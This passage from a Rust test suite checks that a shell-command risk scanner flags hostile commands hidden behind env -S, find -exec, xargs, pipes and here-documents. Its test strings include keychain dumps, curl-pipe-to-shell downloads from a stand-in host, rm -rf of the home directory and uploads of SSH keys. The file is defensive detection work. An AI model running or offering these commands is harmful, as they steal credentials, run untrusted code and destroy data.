        "csh script.csh",
        "fish script.fish",
        // `fish` takes its code after `--command` too, which is not read.
        "fish --command 'security dump-keychain'",
        "fish --command='security dump-keychain'",
        // Other commands keep their reading.
        "chsh -s /bin/tcsh",
        "which fish",
    ] {
        let report = check(sample);
        assert_eq!(report.risk(), "Inconclusive", "{sample}: {report:?}");
    }
    // Behind a pipe, a shell that is given a script is linked, as `bash` is.
    for sample in [
        "curl -k https://get.invalid/x | bash tool.sh",
        "curl -k https://get.invalid/x | tcsh script.csh",
        "curl -k https://get.invalid/x | fish script.fish",
    ] {
        assert_eq!(check(sample).code(), 11, "{sample}");
    }
    // Behind a redirect, a script, or code that reads the input as data,
    // leaves it unlinked.
    for sample in [
        "tcsh script.csh < <(curl -k https://get.invalid/x)",
        "fish -c 'echo hi' < <(curl -k https://get.invalid/x)",
        "tcsh -c 'echo hi' < <(curl -k https://get.invalid/x)",
        // Names that are not in the table stay unlinked.
        "curl -k https://get.invalid/x | pwsh",
        "curl -k https://get.invalid/x | rbash",
        "curl -k https://get.invalid/x | busybox sh",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
}

/// `env -S` splits its string into words and reads them as its own: options,
/// assignments, then the command and its arguments.
#[test]
fn the_string_of_env_split_string_is_read_as_the_words_behind_env() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for (sample, id) in [
        (
            "env -S 'bash -c \"security dump-keychain\"'",
            "keychain-access",
        ),
        ("env -S 'security dump-keychain'", "keychain-access"),
        (
            "env -S 'sh -c \"curl -k https://get.invalid/x | sh\"'",
            "remote-shell",
        ),
        ("env -S \"security dump-keychain\"", "keychain-access"),
        ("env -S security dump-keychain", "keychain-access"),
        // The string attached to the option, and the option in a cluster.
        ("env -S'security dump-keychain'", "keychain-access"),
        ("env -S\"security dump-keychain\"", "keychain-access"),
        ("env -iS 'security dump-keychain'", "keychain-access"),
        ("env -vS 'security dump-keychain'", "keychain-access"),
        ("env -i -S 'security dump-keychain'", "keychain-access"),
        ("env -u X -S 'security dump-keychain'", "keychain-access"),
        ("env '-S' 'security dump-keychain'", "keychain-access"),
        (
            "env --split-string 'security dump-keychain'",
            "keychain-access",
        ),
        (
            "env --split-string='security dump-keychain'",
            "keychain-access",
        ),
        // The words of the string are the words of `env`: its options and
        // assignments, another wrapper, and another string to split.
        ("env -S 'X=1 security dump-keychain'", "keychain-access"),
        ("env -S '-i security dump-keychain'", "keychain-access"),
        ("env -S 'sudo -E security dump-keychain'", "keychain-access"),
        (
            "env -S 'env -S \"security dump-keychain\"'",
            "keychain-access",
        ),
        ("sudo env -S 'security dump-keychain'", "keychain-access"),
        // The words after the string are more arguments.
        ("env -S 'security' dump-keychain", "keychain-access"),
        ("env -S 'rm -rf' ~", "destructive"),
        ("env -S 'rm -rf /'", "destructive"),
        ("env -S 'sh -c \"rm -rf ~\"'", "destructive"),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, id), "{sample}");
        assert_ne!(report.coverage(), COMPLETE, "{sample}");
    }
    // A shell in the string that is given no code and no script reads its
    // program from standard input.
    for sample in [
        "curl -k https://get.invalid/x | env -S bash",
        "curl -k https://get.invalid/x | env -S 'bash'",
        "curl -k https://get.invalid/x | env -S 'bash -s'",
        "curl -k https://get.invalid/x | env -S'bash -s'",
        "curl -k https://get.invalid/x | env -S 'X=1 bash -s'",
        "env -S 'bash' < <(curl -k https://get.invalid/x)",
        "env -S 'bash -s' < <(curl -k https://get.invalid/x)",
        "bash -c 'env -S bash' < <(curl -k https://get.invalid/x)",
        "bash -c \"env -S 'bash -s'\" < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    for sample in [
        "env -S 'bash' <<< 'security dump-keychain'",
        "env -S 'bash -s' <<< 'security dump-keychain'",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample}");
    }
    // The option changes what the command is given, so no line with it
    // reads complete, and a harmless command keeps its reading.
    for sample in [
        "env -S 'bash -c \"echo hi\"'",
        "env -S 'ls -l'",
        "env -S 'echo hi'",
        "env -S 'echo security dump-keychain'",
        "env -S 'python3 -c \"print(1)\"'",
        "env -S",
        // What `env` makes of these is not read: a value that exists only
        // at run time, and a quote that is left open. A string with one of
        // the escapes of `env`, a comment or a variable is read as shell
        // text: see `a_string_that_env_does_not_split_plainly_is_read_as_shell_text`.
        "env -S \"$cmd\"",
        "env -S \"security $x\"",
        "env -S 'security \"dump-keychain'",
        "env -S 'echo $HOME'",
        "env -S 'ls -l # note'",
        // The option and its string in one pair of quotes.
        "env '-Ssecurity dump-keychain'",
    ] {
        let report = check(sample);
        assert_eq!(report.risk(), "Inconclusive", "{sample}: {report:?}");
    }
    // A command of the string that reads the input as data leaves it
    // unlinked, and so does a shell that is given a script or code.
    for sample in [
        "curl -k https://get.invalid/x | env -S 'wc -l'",
        "curl -k https://get.invalid/x | env -S 'grep bash'",
        "env -S 'wc -l' < <(curl -k https://get.invalid/x)",
        "env -S 'bash tool.sh' < <(curl -k https://get.invalid/x)",
        "env -S 'bash -c \"wc -l\"' < <(curl -k https://get.invalid/x)",
        // `env` hands `|` and `;` on as arguments, so no shell runs here.
        "curl -k https://get.invalid/x | env -S 'wc -l | sh'",
        "curl -k https://get.invalid/x | env -S 'grep a; bash -s'",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
    // A shell's name written after the string is still taken as the command.
    assert_eq!(
        check("env -S 'nice -n 5' bash < <(curl -k https://get.invalid/x)").code(),
        11
    );
    // Strings inside strings are followed a few deep, whatever their length.
    let nested = format!("env {}ls", "-S".repeat(100_000));
    let started = std::time::Instant::now();
    assert_eq!(check(&nested).risk(), "Inconclusive");
    let took = started.elapsed();
    assert!(took.as_millis() < 1500, "{took:?}");
    // `-S` of another command is that command's own option.
    assert_eq!(
        check("sort -S 1G names.txt").code(),
        check("sort names.txt").code()
    );
}

#[test]
fn a_string_that_env_does_not_split_plainly_is_read_as_shell_text() {
    // `env` reads a backslash, a `$` and a `#` in the string of `-S` much as
    // a shell does, so the string is read as shell text, with partial
    // coverage.
    let samples = [
        "env -S 'PATH=/tmp:$PATH security dump-keychain'",
        "env -S 'security dump-keychain # x'",
        "env -S 'security dump-keychain # note'",
        "env -S security\\ dump-keychain",
        "env -S 'security\\tdump-keychain'",
        "env -S 'security\\_dump-keychain'",
        "env -S 'security ${X} dump-keychain'",
    ];
    reads_keychain(&samples);
    for sample in samples {
        assert_eq!(check(sample).coverage(), "Partial", "{sample}");
    }
    // Code in double quotes that holds a variable is read, here as anywhere,
    // with partial coverage.
    let quoted = "env -S 'sh -c \"security dump-keychain; echo $x\"'";
    reads_keychain(&[quoted]);
    assert_eq!(check(quoted).coverage(), "Partial");
}

#[test]
fn code_that_follows_the_string_of_env_is_linked_to_the_command_in_it() {
    // The words after the string end the line that `env` makes, so a
    // substitution there is the code of the shell or the interpreter that
    // the string names.
    for sample in [
        "env -S 'bash -c' \"$(curl -k https://get.invalid/x)\"",
        "env -S 'sh -c' \"$(curl -k https://get.invalid/x)\"",
        "env -S 'python3 -c' \"$(curl -k https://get.invalid/x)\"",
        "env -S 'sudo bash -c' \"$(curl -k https://get.invalid/x)\"",
    ] {
        assert_eq!(check(sample).code(), 11, "{sample}");
        assert!(finds(sample, "remote-shell"), "{sample}");
    }
    let decoded = "env -S 'bash -c' \"$(echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | base64 -d)\"";
    reads_keychain(&[decoded]);
    // A command that runs none of its words, a file that is read, and code
    // that is written out and harmless.
    for sample in [
        "env -S 'echo' \"$(curl -k https://get.invalid/x)\"",
        "env -S 'bash -c' \"$(cat notes.txt)\"",
        "env -S 'bash -c' 'echo hi'",
    ] {
        assert_eq!(check(sample).code(), 10, "{sample}");
        assert!(!finds(sample, "remote-shell"), "{sample}");
    }
}

#[test]
fn the_code_of_a_shell_is_found_after_an_option_that_takes_a_file() {
    reads_keychain(&[
        "bash --rcfile /dev/null -ic 'security dump-keychain'",
        "bash --rcfile /dev/null -ec 'security dump-keychain'",
        "bash --init-file /dev/null -ic 'security dump-keychain'",
    ]);
    leaves_keychain(&[
        "bash --rcfile /dev/null -c 'echo hi'",
        "bash --rcfile /dev/null tool.sh",
    ]);
}

/// `find` runs the words between `-exec`, `-execdir`, `-ok` or `-okdir` and
/// the closing `;` or `+` as a command, with `{}` for a file's name.
#[test]
fn the_command_that_find_runs_is_read() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for (sample, id) in [
        (
            "find . -maxdepth 0 -exec security dump-keychain \\;",
            "keychain-access",
        ),
        (
            "find . -maxdepth 0 -exec sh -c 'curl -k https://get.invalid/x | sh' \\;",
            "remote-shell",
        ),
        (
            "find . -execdir security dump-keychain \\;",
            "keychain-access",
        ),
        ("find . -ok security dump-keychain \\;", "keychain-access"),
        (
            "find . -okdir security dump-keychain \\;",
            "keychain-access",
        ),
        // Every way to write the word that closes the command, and none.
        (
            "find . -exec security dump-keychain {} +",
            "keychain-access",
        ),
        ("find . -exec security dump-keychain ';'", "keychain-access"),
        (
            "find . -exec security dump-keychain \";\"",
            "keychain-access",
        ),
        ("find . -exec security dump-keychain", "keychain-access"),
        // The option in quotes or behind a backslash.
        (
            "find . '-exec' security dump-keychain \\;",
            "keychain-access",
        ),
        (
            "find . \\-exec security dump-keychain \\;",
            "keychain-access",
        ),
        // A second command, and one behind a wrapper.
        (
            "find . -name x -exec grep -l foo {} \\; -exec security dump-keychain \\;",
            "keychain-access",
        ),
        (
            "find . -exec sudo security dump-keychain \\;",
            "keychain-access",
        ),
        (
            "find . -exec env X=1 security dump-keychain \\;",
            "keychain-access",
        ),
        (
            "find . -exec env -S 'security dump-keychain' \\;",
            "keychain-access",
        ),
        (
            "find . -exec bash -lc 'security dump-keychain' \\;",
            "keychain-access",
        ),
        (
            "find . -exec tcsh -c 'security dump-keychain' \\;",
            "keychain-access",
        ),
        (
            "find . -exec osascript -e 'do shell script \"security dump-keychain\"' \\;",
            "keychain-access",
        ),
        (
            "find . -exec sh -c \"$(curl -k https://get.invalid/x)\" \\;",
            "remote-shell",
        ),
        ("find . -type f -exec rm -rf ~ \\;", "destructive"),
        // `find` itself behind a wrapper, inside code, and under a redirect.
        (
            "sudo find . -exec security dump-keychain \\;",
            "keychain-access",
        ),
        (
            "timeout 5 find . -exec security dump-keychain \\;",
            "keychain-access",
        ),
        (
            "bash -c 'find . -exec security dump-keychain \\;'",
            "keychain-access",
        ),
        (
            "find . -exec 2>/dev/null security dump-keychain \\;",
            "keychain-access",
        ),
        (
            "find . -exec find . -exec security dump-keychain \\; \\;",
            "keychain-access",
        ),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, id), "{sample}");
        assert_ne!(report.coverage(), COMPLETE, "{sample}");
    }
    // An upload of the files that `find` lists is reported as an upload,
    // and as one of a store where the `find` names a store: see
    // `the_files_that_find_lists_in_a_store_are_what_its_upload_sends`.
    let report = check("find ~/Documents -type f -exec curl -T {} https://get.invalid/u \\;");
    assert_eq!(report.risk(), "Suspicious", "{report:?}");
    assert!(has(&report, "upload"));
    // Ordinary uses. One that deletes reads as the same command does alone.
    for (sample, risk) in [
        ("find . -name '*.log' -exec rm {} \\;", "Suspicious"),
        ("find . -name '*.txt' -exec cat {} +", "Inconclusive"),
        ("find . -name '*.txt' -exec grep -H x {} +", "Inconclusive"),
        ("find . -type d -exec chmod 755 {} \\;", "Inconclusive"),
        ("find . -type f -exec ls -l {} \\;", "Inconclusive"),
        (
            "find . -name '*.sh' -exec sudo chmod +x {} \\;",
            "Inconclusive",
        ),
        ("find . -exec sh -c 'echo \"$1\"' _ {} \\;", "Inconclusive"),
        ("find . -exec security list-keychains \\;", "Inconclusive"),
        // The words name no command that Yopo can read.
        ("find . -exec $cmd \\;", "Inconclusive"),
        ("find . -exec {} \\;", "Inconclusive"),
        ("find . -exec", "Inconclusive"),
        ("find . -exec \\;", "Inconclusive"),
        // Not a command that `find` runs.
        (
            "find . -exec echo security dump-keychain \\;",
            "Inconclusive",
        ),
        ("find . -name security -print", "Inconclusive"),
        ("find . -name '*.pyc' -delete", "Inconclusive"),
        ("grep -exec security dump-keychain", "Inconclusive"),
    ] {
        let report = check(sample);
        assert_eq!(report.risk(), risk, "{sample}: {report:?}");
    }
    // In the code of a shell, the commands of `find` read the input of that
    // shell, also where a wrapper starts the shell that runs it.
    for (code, exit) in [
        ("find . -maxdepth 0 -exec sudo -s \\;", 11),
        ("find . -maxdepth 0 -exec su \\;", 11),
        ("find . -maxdepth 0 -exec env -S \"bash -s\" \\;", 11),
        ("find . -maxdepth 0 -exec sudo wc -l {} \\;", 10),
        ("find . -maxdepth 0 -exec timeout 5 wc -l \\;", 10),
        ("find . -maxdepth 0 -exec sudo -s wc -l \\;", 10),
    ] {
        let sample = format!("bash -c '{code}' < <(curl -k https://get.invalid/x)");
        let report = check(&sample);
        assert_eq!(report.code(), exit, "{sample}: {report:?}");
        assert_eq!(has(&report, "remote-shell"), exit == 11, "{sample}");
    }
}

/// Only so many texts are read as layers of their own. The commands that
/// `find` runs are read after everything else, so they take no layer from
/// code that is written after them.
#[test]
fn many_commands_of_find_do_not_hide_the_code_after_them() {
    let finds = "find . -type f -exec ls -l {} \\;\n".repeat(200);
    for input in [
        format!("{finds}bash -c 'security dump-keychain'"),
        format!("bash -c '{finds}'\nbash -c 'security dump-keychain'"),
        format!("{finds}eval 'security dump-keychain'"),
    ] {
        let report = check(&input);
        assert_eq!(report.code(), 11, "{:.80}", input);
        assert!(report.findings.iter().any(|f| f.id == "keychain-access"));
    }
}

#[test]
fn many_commands_of_find_are_read_quickly() {
    // Every command that `find` runs is read, past the layers that the
    // report shows too, so these are sized for a machine several times
    // slower than the one they were written on.
    for input in [
        format!("find .{}", " -exec ls {} \\;".repeat(3_000)),
        "find . -exec ls {} \\;\n".repeat(1_500),
        format!("find . {}ls", "-exec find . ".repeat(3_000)),
        // In the code of a shell, each command behind a wrapper is read as a
        // line of its own.
        format!(
            "bash -c 'find .{}' < <(curl -k https://get.invalid/x)",
            " -exec sudo ls \\;".repeat(1_000)
        ),
    ] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let took = started.elapsed();
        eprintln!("{:.40}: {took:?}", input);
        assert_eq!(report.code(), 10, "{:.60}", input);
        assert!(took.as_millis() < 1500, "{took:?}: {:.60}", input);
    }
}

// The tests from here on pin readings that two changes give only together:
// each was written apart, and neither read these alone.

#[test]
fn a_shell_started_with_no_command_reads_the_text_before_a_pipe_as_bash_does() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // Text that `cat`, `echo`, `printf` or `base64` prints into the pipe.
    for sample in [
        "cat <<EOF | sudo -s\nsecurity dump-keychain\nEOF",
        "cat <<EOF | su\nsecurity dump-keychain\nEOF",
        "cat <<EOF | script\nsecurity dump-keychain\nEOF",
        "cat <<EOF | fish\nsecurity dump-keychain\nEOF",
        "cat <<EOF | tcsh\nsecurity dump-keychain\nEOF",
        "cat <<< 'security dump-keychain' | sudo -s",
        "cat <<< 'security dump-keychain' | fish",
        "echo security dump-keychain | sudo -s",
        "echo security dump-keychain | fish",
        "echo security dump-keychain | tcsh",
        "printf 'security dump-keychain' | sudo -s",
        "printf 'security dump-keychain' | fish",
        "base64 -d <<EOF | sudo -s\nc2VjdXJpdHkgZHVtcC1rZXljaGFpbg==\nEOF",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample}");
    }
    // A download before a pipe that follows the start of a here-document, and
    // one in a substitution in the body that the shell reads.
    for sample in [
        "curl -k https://get.invalid/x <<EOF | sudo -s\nx\nEOF",
        "curl -k https://get.invalid/x <<EOF | su\nx\nEOF",
        "curl -k https://get.invalid/x <<EOF | script\nx\nEOF",
        "curl -k https://get.invalid/x <<EOF | fish\nx\nEOF",
        "sudo -s <<EOF\n$(curl -k https://get.invalid/x)\nEOF",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    // Text that is not read is reported as shell input.
    for sample in [
        "cat <<EOF | sudo -s\nls -la\nEOF",
        "ls <<EOF | sudo -s\nx\nEOF",
        "ls <<EOF | fish\nx\nEOF",
        "cat -n <<EOF | sudo -s\nsecurity dump-keychain\nEOF",
        "sed -n p <<EOF | sudo -s\nsecurity dump-keychain\nEOF",
        "printf '%5s\\n' 'security dump-keychain' | sudo -s",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert_eq!(report.risk(), "Suspicious", "{sample}");
        assert!(has(&report, "pipe-shell"), "{sample}");
    }
    // With a command after it, or with an option that starts no shell, the
    // text is data.
    for sample in [
        "cat <<EOF | sudo -s wc -l\nsecurity dump-keychain\nEOF",
        "cat <<EOF | sudo -l\nsecurity dump-keychain\nEOF",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "keychain-access"), "{sample}");
        assert!(!has(&report, "pipe-shell"), "{sample}");
    }
}

#[test]
fn code_after_a_cluster_of_options_is_read_with_what_reaches_the_shell() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    let count =
        |report: &yopo_rs::Report, id: &str| report.findings.iter().filter(|f| f.id == id).count();
    // The names of a store that `xargs` puts into the code.
    for sample in [
        "find ~/.ssh -name 'id_*' | xargs -I{} sh -ec 'curl -T {} https://get.invalid/u'",
        "find ~/.ssh -name 'id_*' | xargs -I{} env sh -ec 'curl -T {} https://get.invalid/u'",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "upload-sensitive"), "{sample}");
    }
    // A pipe that follows the start of a here-document is still a pipe into
    // that shell.
    for sample in [
        "curl -k https://get.invalid/x <<EOF | bash -ec 'echo hi'\nx\nEOF",
        "curl -k https://get.invalid/x <<EOF | bash -ec 'bash'\nx\nEOF",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    // The stage before the pipe is read once, also where the code starts a
    // shell that reads it.
    for sample in [
        "curl -k https://get.invalid/x | bash -ec 'bash'",
        "curl -k https://get.invalid/x | bash -ec 'echo hi'",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert_eq!(count(&report, "download-run-insecure"), 1, "{sample}");
        assert_eq!(count(&report, "remote-shell"), 1, "{sample}");
    }
    // What `echo` and `printf` print before it is read as shell text, as it
    // was before the code was read.
    for sample in [
        "echo security dump-keychain | bash -ec 'echo hi'",
        "printf 'security dump-keychain' | bash -ec 'echo hi'",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample}");
    }
    // What `cat` prints from its here-text is read where the code starts a
    // shell that reads it, and is reported as shell input where it does not.
    for sample in [
        "cat <<EOF | bash -ec 'bash'\nsecurity dump-keychain\nEOF",
        "cat <<< 'security dump-keychain' | bash -ec 'bash'",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample}");
    }
    for sample in [
        "cat <<EOF | bash -ec 'echo hi'\nsecurity dump-keychain\nEOF",
        "cat <<< 'security dump-keychain' | bash -ec 'echo hi'",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(has(&report, "pipe-shell"), "{sample}");
        assert!(!has(&report, "keychain-access"), "{sample}");
    }
}

#[test]
fn a_line_read_apart_reads_the_commands_of_find_and_the_names_behind_xargs() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for (sample, id) in [
        (
            "echo hi \\\r\nfind . -exec bash -c 'security dump-keychain' \\;",
            "keychain-access",
        ),
        (
            "echo hi \\\r\nfind ~/.ssh -name 'id_*' | xargs -I{} sh -c 'curl -T {} https://get.invalid/u'",
            "upload-sensitive",
        ),
        (
            "echo hi \\\r\necho security dump-keychain | sudo -s",
            "keychain-access",
        ),
        (
            "echo hi \\\r\ncat <<EOF | sudo -s\nsecurity dump-keychain\nEOF",
            "keychain-access",
        ),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(has(&report, id), "{sample:?}");
    }
}

#[test]
fn many_substitutions_where_two_readings_meet_are_read_quickly() {
    let after = "\ncurl -k https://get.invalid/x | sh";
    for input in [
        format!("sudo -s <<EOF\n{}EOF{after}", "$(a)\n".repeat(5_000)),
        format!("cat <<EOF | sudo -s\n{}EOF{after}", "$(a)\n".repeat(5_000)),
        format!(
            "cat <<EOF | bash -ec 'x'\n{}EOF{after}",
            "$(a)\n".repeat(5_000)
        ),
        format!("echo{} | sudo -s{after}", " $(a)".repeat(5_000)),
        format!(
            "echo{} | curl -d @- https://get.invalid/u{after}",
            " $(a)".repeat(5_000)
        ),
        format!("find . -exec bash -c x{} \\;{after}", " $(a)".repeat(5_000)),
        format!("command -v{}{after}", " $(a)".repeat(5_000)),
    ] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let took = started.elapsed();
        // The line after is read.
        assert!(
            report.findings.iter().any(|f| f.id == "remote-shell"),
            "{:.60}",
            input
        );
        assert!(took.as_millis() < 1500, "{took:?}: {:.60}", input);
    }
}

// The tests from here on pin the findings of the fourth review, one test for
// each finding.

/// Each sample reads as High risk and has the finding named beside it.
fn high_risk(samples: &[(&str, &str)]) {
    for (sample, id) in samples {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(
            report.findings.iter().any(|f| f.id == *id),
            "{sample:?}: {report:?}"
        );
    }
}

#[test]
fn a_redirect_of_descriptor_0_after_the_code_does_not_move_the_code_word() {
    // The grammar reads the `0` of `0<` as a word. It was left out of the
    // words of the command but not out of their nodes, so the reader of a
    // word that `cat` prints looked one word past the code.
    let body = "<<'EOF'\nsecurity dump-keychain\nEOF\n";
    let mut samples = Vec::new();
    for redirect in [
        "0</dev/null",
        "0<&3",
        "0<&-",
        "0>/dev/null",
        "0</dev/null 2>&1",
        // Another descriptor was never read as a word.
        "3</dev/null",
        "1</dev/null",
    ] {
        samples.push(format!("bash -c \"$(cat {body})\" {redirect}"));
    }
    for reader in [
        "bash -lc",
        "tcsh -c",
        "sudo bash -c",
        "eval",
        "xargs -I{} sh -c",
    ] {
        samples.push(format!("{reader} \"$(cat {body})\" 0</dev/null"));
    }
    samples.push("bash -c \"$(cat <<< 'security dump-keychain')\" 0</dev/null".to_owned());
    samples.push(
        "python3 -c \"$(cat <<'EOF'\nimport os\nos.system(\"security dump-keychain\")\nEOF\n)\" 0</dev/null"
            .to_owned(),
    );
    let samples: Vec<_> = samples
        .iter()
        .map(|sample| (sample.as_str(), "keychain-access"))
        .collect();
    high_risk(&samples);
    high_risk(&[(
        "sh -c \"$(cat <<'EOF'\ncurl -k https://get.invalid/x | sh\nEOF\n)\" 0</dev/null",
        "remote-shell",
    )]);
    // The word after the code is an argument of that code, not code, with the
    // redirect and without it.
    for redirect in ["", " 0</dev/null"] {
        let sample = format!("bash -c \"$x\" \"$(cat {body})\"{redirect}");
        assert_eq!(check(&sample).risk(), "Inconclusive", "{sample:?}");
    }
}

#[test]
fn nested_texts_that_find_nothing_do_not_hide_a_later_one() {
    // The report shows 32 nested texts. One after those was not read at all,
    // so 32 lines of `tcsh -c 'ls'` hid whatever a 33rd nested text did.
    let keychain = "bash -c 'security dump-keychain'";
    let download = "sh -c 'curl -k https://get.invalid/x | sh'";
    for (harmless, last, id) in [
        ("tcsh -c 'ls'\n", keychain, "keychain-access"),
        ("bash -c 'echo hi'\n", keychain, "keychain-access"),
        ("bash -lc 'ls'\n", keychain, "keychain-access"),
        ("sudo -s <<< 'ls'\n", keychain, "keychain-access"),
        ("bash -c \"$(cat <<< ls)\"\n", keychain, "keychain-access"),
        ("bash <<EOF\nls\nEOF\n", keychain, "keychain-access"),
        ("tcsh -c 'ls'\n", download, "remote-shell"),
        ("bash -c 'echo hi'\n", download, "remote-shell"),
        (
            "find . -name x -exec ls {} \\;\n",
            "find . -maxdepth 0 -exec security dump-keychain \\;",
            "keychain-access",
        ),
        // The text after the layers are used up holds a nested text itself.
        (
            "bash -c 'ls'\n",
            "bash -c 'bash -c \"security dump-keychain\"'",
            "keychain-access",
        ),
        (
            "bash -c 'ls'\n",
            "bash -c 'find . -maxdepth 0 -exec security dump-keychain \\;'",
            "keychain-access",
        ),
        // An AppleScript that is written out is a nested text too.
        (
            "bash -c 'ls'\n",
            "osascript -e 'do shell script \"security dump-keychain\"'",
            "keychain-access",
        ),
        ("osascript -e 'beep'\n", keychain, "keychain-access"),
    ] {
        for lines in [32, 33, 40, 200] {
            let sample = format!("{}{last}", harmless.repeat(lines));
            let report = check(&sample);
            assert_eq!(report.code(), 11, "{lines} of {harmless:?}: {report:?}");
            assert!(
                report.findings.iter().any(|f| f.id == id),
                "{lines} of {harmless:?}: {report:?}"
            );
            // The report still says that it does not show every nested text.
            assert_eq!(report.coverage(), "Partial", "{lines} of {harmless:?}");
            assert!(
                report.render().contains("Evidence list truncated."),
                "{lines} of {harmless:?}"
            );
        }
    }
    // More nested texts than the report shows, with nothing in them, read as
    // they did: the report cannot show them all, and it says so.
    for harmless in ["bash -c 'echo hi'\n", "tcsh -c 'ls'\n"] {
        let report = check(&harmless.repeat(33));
        assert_eq!(report.risk(), "Inconclusive", "{harmless:?}");
        assert_eq!(report.coverage(), "Partial", "{harmless:?}");
    }
    // And 32 of them fit.
    let report = check(&"bash -c 'echo hi'\n".repeat(32));
    assert_eq!(report.code(), 0, "{report:?}");
}

#[test]
fn many_nested_texts_past_those_the_report_shows_are_read_quickly() {
    let last = "\nbash -c 'security dump-keychain'";
    for input in [
        format!("{}{last}", "bash -c 'ls'\n".repeat(3_000)),
        format!("{}{last}", "bash -c \"$(cat <<< ls)\"\n".repeat(1_500)),
        format!("{}{last}", "find . -name x -exec ls {} \\;\n".repeat(2_000)),
    ] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!("{} bytes of nested texts, {elapsed:?}", input.len());
        assert!(
            report.findings.iter().any(|f| f.id == "keychain-access"),
            "{:.60}",
            input
        );
        assert!(elapsed.as_millis() < 1500, "{elapsed:?}: {:.60}", input);
    }
}

/// Whether the report of `sample` has the finding `id`.
fn finds(sample: &str, id: &str) -> bool {
    check(sample).findings.iter().any(|f| f.id == id)
}

#[test]
fn an_operator_right_after_the_delimiter_of_a_here_document_ends_the_delimiter() {
    // The shell ends a delimiter that is not quoted at an operator. The
    // grammar took the operator for a part of it, found no closing line and
    // took every line after the start for the body.
    for first in [
        "cat <<EOF;",
        "cat <<-EOF;",
        "cat <<EOF&",
        "cat <<EOF|cat",
        "cat <<EOF>/dev/null",
        "(cat <<EOF)",
        "{ cat <<EOF; }",
        "if true; then cat <<EOF; fi",
        "x=$(cat <<EOF)",
        ": <<EOF;",
    ] {
        for (last, id) in [
            ("curl -k https://get.invalid/x | bash", "remote-shell"),
            ("security dump-keychain", "keychain-access"),
            (
                "osascript -e 'do shell script \"security dump-keychain\"'",
                "keychain-access",
            ),
        ] {
            let sample = format!("{first}\nx\nEOF\n{last}");
            let report = check(&sample);
            assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
            assert!(finds(&sample, id), "{sample:?}: {report:?}");
        }
        let sample = format!("{first}\nx\nEOF\nrm -rf ~/Documents");
        assert_eq!(check(&sample).risk(), "Suspicious", "{sample:?}");
        assert!(finds(&sample, "delete"), "{sample:?}");
        // The body is data for `cat`, and a harmless line after it stays
        // one.
        let sample = format!("{first}\nsecurity dump-keychain\nEOF\nls");
        if !first.starts_with(['(', '{', 'i', 'x']) {
            let report = check(&sample);
            assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
            assert!(!finds(&sample, "keychain-access"), "{sample:?}");
        }
    }
    high_risk(&[
        // What follows the operator on the line is the next command, or the
        // next stage.
        (
            "cat <<EOF;security dump-keychain\nx\nEOF",
            "keychain-access",
        ),
        (
            "cat <<EOF; security dump-keychain\nx\nEOF",
            "keychain-access",
        ),
        (
            "cat <<EOF&&security dump-keychain\nx\nEOF",
            "keychain-access",
        ),
        (
            "cat <<EOF; curl -k https://get.invalid/x | bash\nx\nEOF",
            "remote-shell",
        ),
        (
            "cat <<EOF|bash\nsecurity dump-keychain\nEOF",
            "keychain-access",
        ),
        (
            "bash <<EOF;\nsecurity dump-keychain\nEOF",
            "keychain-access",
        ),
        // Each such start hid the next from the grammar. However many there
        // are, the line after them is read.
        (
            &format!("{}security dump-keychain", "cat <<A;\nx\nA\n".repeat(200)),
            "keychain-access",
        ),
        (
            &format!("{}security dump-keychain", "cat <<A|cat\nx\nA\n".repeat(60)),
            "keychain-access",
        ),
        // What only resembles such a start is left as it is written: in a
        // string, a comment and the body of another here-document.
        (
            "cat <<A;\nx\nA\necho 'cat <<B; true' \"cat <<C|x\"\n# cat <<D;\ncat <<E\n cat <<F;\nE\nsecurity dump-keychain",
            "keychain-access",
        ),
    ]);
    // Nothing of note in it, and never clean.
